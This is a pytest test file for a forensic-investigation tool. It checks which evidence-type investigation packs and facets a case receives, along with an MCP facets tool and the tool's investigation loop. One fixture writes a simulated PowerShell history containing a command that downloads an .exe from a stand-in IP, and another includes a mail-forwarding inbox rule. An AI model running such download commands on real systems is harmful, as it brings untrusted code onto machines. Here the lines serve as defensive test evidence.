"""What to look at by the kind of evidence a case holds (Sprint 2B Pillar 3): the DFIQ-shaped packs, the facets a case
gets, what it has of each (coverage_hint), the MCP tool that gives them and the loop the instructions say."""
from __future__ import annotations

import json
from contextlib import closing

import orjson
import pytest

import net_build as nb
from casestrata.core import connect, control, dfiq
from casestrata.core.ingest.engine import Engine
from casestrata.core.mcp_server import INSTRUCTIONS, NOT_STEPS, Server
from test_core_engine import case  # noqa: F401  (a fixture)

UAL = [{"CreationTime": "2022-10-22T10:11:12", "Id": "a1", "Operation": "UserLoggedIn", "OrganizationId": "org1",
        "RecordType": 15, "UserId": "bob@contoso.com", "Workload": "AzureActiveDirectory", "ClientIP": "203.0.113.9:51514"},
       {"CreationTime": "2022-10-22T10:12:00", "Id": "a2", "Operation": "New-InboxRule", "OrganizationId": "org1",
        "UserId": "bob@contoso.com", "Workload": "Exchange", "ClientIP": "203.0.113.9:443", "ObjectId": "fwd-all"}]


def load(case, folder) -> None:
    with closing(connect.open_control(case)) as conn:
        control.request(conn, "register_root", {"path": str(folder), "label": "evidence", "source_class": "collection"},
                        requested_by="human", approval_uid="apr_1")
    assert Engine(case, workers=2).run(once=True)
    with closing(connect.open_control(case)) as conn:
        control.request(conn, "ingest", {"root_id": 1}, requested_by="human")
    assert Engine(case, workers=2).run(once=True)


def facets_of(case, domain=None) -> dict:
    with closing(connect.open_evidence(case, "viewer")) as ev, closing(connect.open_analysis(case, "viewer")) as an:
        return dfiq.facets(ev, an, domain=domain)


def by_id(found: dict) -> dict:
    return {f["facet"]: f for f in found["facets"]}


@pytest.fixture
def cloud_case(case, tmp_path):
    folder = tmp_path / "m365"
    folder.mkdir()
    (folder / "audit.json").write_bytes(b"\n".join(orjson.dumps(r) for r in UAL))
    load(case, folder)
    return case


@pytest.fixture
def windows_case(case, tmp_path):
    folder = tmp_path / "kape"
    logs = folder / "C" / "Windows" / "System32" / "winevt" / "Logs"
    logs.mkdir(parents=True)
    (logs / "Security.evtx").write_bytes(b"not an event log" * 64)          # held, but read into nothing
    history = folder / "C" / "Users" / "bob" / "AppData" / "Roaming" / "Microsoft" / "Windows" / "PowerShell" / "PSReadLine"
    history.mkdir(parents=True)
    (history / "ConsoleHost_history.txt").write_text("whoami\nInvoke-WebRequest http://203.0.113.9/a.exe\n",
                                                      encoding="utf-8")
    (folder / "c.pcap").write_bytes(nb.pcap(nb.session()))
    (folder / "host.mem").write_bytes(b"\x00" * 8192)
    load(case, folder)
    return case


# --- the packs ---------------------------------------------------------------------------------------------------

def test_the_four_packs_load_and_name_only_entries_and_adapters_there_are():
    packs = dfiq.packs()
    assert tuple(p.domain for p in packs) == dfiq.DOMAINS
    for pack in packs:
        assert pack.applies and pack.facets
        assert all(f.domain == pack.domain and f.questions for f in pack.facets)
    ids = [f.id for p in packs for f in p.facets] + [q.id for p in packs for f in p.facets for q in f.questions]
    assert len(ids) == len(set(ids))


@pytest.mark.parametrize("change, problem", [
    (lambda d: d.update(applies=["no_such_entry"]), "no such entries"),
    (lambda d: d["scenarios"][0]["facets"][0].update(tools=["nmap"]), "no such adapters"),
    (lambda d: d["scenarios"][0]["facets"].append(dict(d["scenarios"][0]["facets"][0])), "named twice"),
    (lambda d: d.update(schema=2), "schema: 1"),
    (lambda d: d["scenarios"][0]["facets"][0].update(questions=[]), "with questions"),
])
def test_a_pack_that_names_what_is_not_there_is_refused(change, problem):
    import yaml
    from casestrata.core.ingest.tools import ADAPTERS
    from casestrata.core.normalize import artifacts
    data = yaml.safe_load((dfiq.HERE / "windows.yaml").read_text(encoding="utf-8"))
    change(data)
    known = frozenset(e.id for e in artifacts.table().entries)
    with pytest.raises(dfiq.DfiqError, match=problem):
        dfiq._pack("windows", data, known, frozenset(ADAPTERS))


# --- the facets a case gets ------------------------------------------------------------------------------------

def test_an_m365_case_gets_the_cloud_pack_alone(cloud_case):
    found = facets_of(cloud_case)
    assert found["domains"] == ["cloud"]
    assert set(found["not_in_case"]) == {"windows", "linux", "network"}
    assert {f["domain"] for f in found["facets"]} == {"cloud"}
    facets = by_id(found)
    assert facets["cld.mail"]["coverage_hint"] == "interpreted"
    assert facets["cld.mail"]["artifacts_seen"] == {"m365_ual": ["interpreted"]}
    assert facets["cld.identity"]["coverage_hint"] == "missing"        # no Entra, CloudTrail, Okta here
    assert facets["cld.identity"]["artifacts_missing"] == ["entra_logs", "cloudtrail", "okta", "gcp_audit", "gworkspace"]
    assert all(q["approaches"] for f in found["facets"] for q in f["questions"])


def test_a_windows_case_with_a_capture_gets_the_windows_and_network_packs_alone(windows_case):
    found = facets_of(windows_case)
    assert found["domains"] == ["windows", "network"]
    assert set(found["not_in_case"]) == {"linux", "cloud"}
    facets = by_id(found)
    # a memory image and a capture an adapter can read here: the facets that need them say so, with the streams
    memory = facets["win.memory"]
    assert (memory["coverage_hint"], memory["local_tools"]) == ("A_local_cli", ["vol3"])
    assert len(memory["target_streams"]) == 1 and memory["target_streams"][0].startswith("st:")
    depth = facets["net.pcap_depth"]
    # Sprint 3: the files carried over HTTP, SMB and IMF come out of the same capture with tshark_objects
    assert (depth["coverage_hint"], depth["local_tools"]) == ("A_local_cli", ["tshark", "tshark_objects"])
    # the capture was read into connections: the facets that rely on it are interpreted, not to run a tool for
    assert facets["net.c2"]["coverage_hint"] == "interpreted"
    # the event log is held but read into nothing; the PowerShell history was read
    assert facets["win.lateral"]["coverage_hint"] == "partial"
    assert facets["win.lateral"]["artifacts_seen"]["evtx"] != ["interpreted"]
    assert facets["win.persistence"]["coverage_hint"] == "missing"


def test_one_domain_of_the_case_can_be_asked_for(windows_case):
    found = facets_of(windows_case, domain="network")
    assert found["domains"] == ["windows", "network"]          # what the case has is still said in full
    assert {f["domain"] for f in found["facets"]} == {"network"}
    assert facets_of(windows_case, domain="cloud")["facets"] == []


# --- the MCP tool and the loop -----------------------------------------------------------------------------------

def call(server, name, **arguments):
    reply = server.handle({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                           "params": {"name": name, "arguments": arguments}})
    return json.loads(reply["result"]["content"][0]["text"]), reply["result"]["isError"]


def test_the_mcp_tool_gives_the_facets_and_is_no_step_of_the_map(cloud_case):
    with closing(Server(cloud_case)) as server:
        listed = server.handle({"jsonrpc": "2.0", "id": 0, "method": "tools/list", "params": {}})
        tool = next(t for t in listed["result"]["tools"] if t["name"] == "investigation_facets")
        assert "from" not in tool["inputSchema"]["properties"]
        assert tool["inputSchema"]["properties"]["domain"]["enum"] == list(dfiq.DOMAINS)
        body, error = call(server, "investigation_facets")
        assert not error and body["domains"] == ["cloud"] and body["facets"]
        body, error = call(server, "investigation_facets", domain="mainframe")
        assert error and body["code"] == "E_INVALID_PARAMS"
        body, error = call(server, "investigation_facets", path="C:/Windows")
        assert error and body["code"] == "E_INVALID_PARAMS"
    assert "investigation_facets" in NOT_STEPS


def test_the_instructions_are_the_five_step_loop_with_the_rules_kept():
    lines = INSTRUCTIONS.splitlines()
    steps = [line for line in lines if line[:2] in ("1.", "2.", "3.", "4.", "5.")]
    assert [s.split(":")[0] for s in steps] == ["1. 사각지대 선확인", "2. 이중 트랙", "3. Zero-Hit", "4. 경쟁 가설(ACH)",
                                                "5. Gap-to-Action 마감"]
    assert "investigation_facets" in steps[1] and "group_counts" in steps[2] and "mark_gap" in steps[3]
    assert "A_local_cli" in steps[4] and "propose_tool_run" in steps[4] and "C_external_handoff" in steps[4]
    for rule in ("untrusted_evidence", "check_expected", "says_none", "propose_evidence_root", "next_cursor",
                 "from(출발한 단서의 참조)", "focus_suggest"):
        assert rule in INSTRUCTIONS
